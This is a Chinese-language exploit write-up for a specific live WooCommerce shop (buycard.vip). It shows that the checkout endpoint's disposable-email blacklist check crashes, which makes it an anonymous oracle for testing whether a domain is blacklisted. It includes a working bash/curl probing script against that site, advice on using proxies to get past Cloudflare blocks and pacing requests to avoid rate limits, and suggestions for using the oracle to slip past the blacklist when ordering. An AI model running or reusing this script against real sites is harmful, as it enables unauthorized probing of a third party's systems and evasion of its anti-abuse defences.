# 结账 billing_email 黑名单校验崩溃 → 黑名单 0/1 预言机

## 结论
`POST /?wc-ajax=checkout` 的「一次性邮箱域名黑名单」校验路径存在未捕获 PHP 致命错误：传任一黑名单域时源站返回非 2xx，被 Cloudflare 合成为 **520 / 16B / `text/plain` "error code: 520"**；传非黑名单域/空 body 时同一 handler 正常回 **200 / 272B / "Sorry, your session has expired"**。因此 `520` vs `200/272B` 构成匿名可用的「某邮箱域是否在站内黑名单」二值预言机，同时说明该黑名单实现缺 try/catch 与入参兜底。

## 前置条件
1. 出口能拿到干净 200（本族直连常被 Cloudflare 打 403 "Attention Required"，需换出口/受管代理）。每轮必须先用 `/wp-links-opml.php` 自证，期望 **200 / 186B / text/xml "Links for BuyCard"**。
2. 零账号、零 Cookie、零 nonce 即可；无需购物车（缺购物车时正常回落 session expired，正好当阳性基线）。
3. 路径形态必须用 `/?wc-ajax=checkout`（该站 `/wp-json/...` 被 CF 统一打 520，别混用）。
4. 串行 3~5s/发，避免 CF 限频。

## 请求模板
```
POST /?wc-ajax=checkout HTTP/1.1
Host: <target>
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded

billing_email=<待测地址>&terms=1&billing_country=EG&payment_method=quantapay
```
> 除 `billing_email` 外其余字段保持不变（它们不是变量）。`payment_method` 需为站点已注册网关；无效网关会先返回 "Invalid payment method."，走不到黑名单分支。

## 可复现脚本
```bash
#!/usr/bin/env bash
T="${T:-https://buycard.vip}"
PROXY="${PROXY:-socks5h://127.0.0.1:17890}"          # 换成你能拿干净 200 的出口；直连可用 --noproxy '*'
UA="${UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36}"
C=(curl -sk -m 30 --proxy "$PROXY" -A "$UA")

gate() {   # 信道自证，不通过则本轮样本作废
  local o; o=$("${C[@]}" "$T/wp-links-opml.php" -o /dev/null -w '%{http_code} %{size_download}')
  echo "gate: $o"
  [ "$o" = "200 186" ] || { echo "!! 出口不干净（403/其它尺寸），停止"; return 1; }
}

probe() {  # $1 = billing_email
  gate || return 2
  local code size
  read -r code size < <("${C[@]}" -X POST "$T/?wc-ajax=checkout" \
      -H 'X-Requested-With: XMLHttpRequest' \
      -H 'Content-Type: application/x-www-form-urlencoded' \
      --data-urlencode "billing_email=$1" \
      --data 'terms=1&billing_country=EG&payment_method=quantapay' \
      -o "/tmp/bc_$(printf '%s' "$1" | md5sum | cut -c1-8).body" \
      -w '%{http_code} %{size_download}')
  echo "$1 -> ${code}/${size}B"
}

# 0) 阴性基线：空 body（不应崩）
"${C[@]}" -X POST "$T/?wc-ajax=checkout" -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Content-Type: application/x-www-form-urlencoded' --data '' \
  -o /dev/null -w 'empty-body -> %{http_code} %{size_download}\n'

# 1) 阳性基线：普通邮箱必须 200/272B
probe "ahmed58386test@gmail.com"

# 2) 待测域逐个判定
for D in fldubai.com example.com mailinator.com guerrillamail.com yopmail.com temp-mail.org; do
  probe "bc1794298260@$D"; sleep 4
done
```

## 判据（先 gate 后判，缺一不可）
| 观察 | 判定 |
|---|---|
| gate `200/186B` + 待测域 `520/16B` "error code: 520" | **该域命中黑名单校验分支且触发致命错误（阳性）** |
| gate `200/186B` + 待测域 `200/272B` "Sorry, your session has expired" | **该域未被黑名单拦截（阴性）** |
| 空 body / `billing_email` 为非邮箱串 → `200/272B` | 证明崩溃由域名触发，不是缺参/格式校验 |
| `?wc-ajax=zzz_nonexistent` → `200/0B` | 未知 action 返回空，避免把 0B 当异常 |

对照锚点（历史实测）：黑名单侧 `fldubai.com / example.com / mailinator.com / guerrillamail.com / yopmail.com / temp-mail.org` = 6/6 均 520/16B；白名单侧 `gmail.com / outlook.com / 2u5.roomsranked.com / 随机 .tld` = 4/4 均 200/272B。
浏览器侧同一请求体返回 CF 整页 520（约 7.3KB），说明非 curl 特有，源站确实非 2xx。

## 失败/误判的常见原因
1. **出口脏**：直接看到 403 "Attention Required" 或 gate 不是 200/186B → 结论全部作废，换出口。这是本族最常见的假阴性来源。
2. **路径形态错**：用 `/wp-json/...` 或 `admin-ajax.php?action=...` 打不到同一 handler；该站 `/wp-json/` 本身恒 520，会伪造出全部"命中"的假阳性。
3. **网关先拦**：`payment_method` 填了未注册网关，先回 "Invalid payment method."（另一套字节基线），走不到邮箱校验分支。
4. **站点改版**：黑名单被移除或加了兜底后，所有域都会回到 200/272B —— 此时不是"全都不在黑名单"，而是该缺陷已修复，需用已知黑名单域（如 mailinator.com）做正控确认探针仍然有效。
5. **CF 错误页被定制**：520 的 body 大小可能变化（如整页 7KB），判定以 **HTTP 状态码 520 + 源站非 2xx 语义**为主，`16B "error code: 520"` 只是 curl 直取时的常见形态。
6. **非 Cloudflare 前置**：源站会直接回 500（PHP fatal），判据改为 500/200 二分，语义相同。

## 影响与延伸
- 低危但可无限次匿名调用（无 nonce、无限速迹象）：可批量判定任意域名是否在站内黑名单（供应商/竞品域名、临时邮箱服务清单测绘），并为后续「绕过黑名单注册/下单」提供精确的正负样本。
- 同一 handler 的其他分支也有独立基线（如 session expired 272B），改动任一非邮箱字段前先重跑基线校准，避免把字段校验的字节差误读成黑名单命中。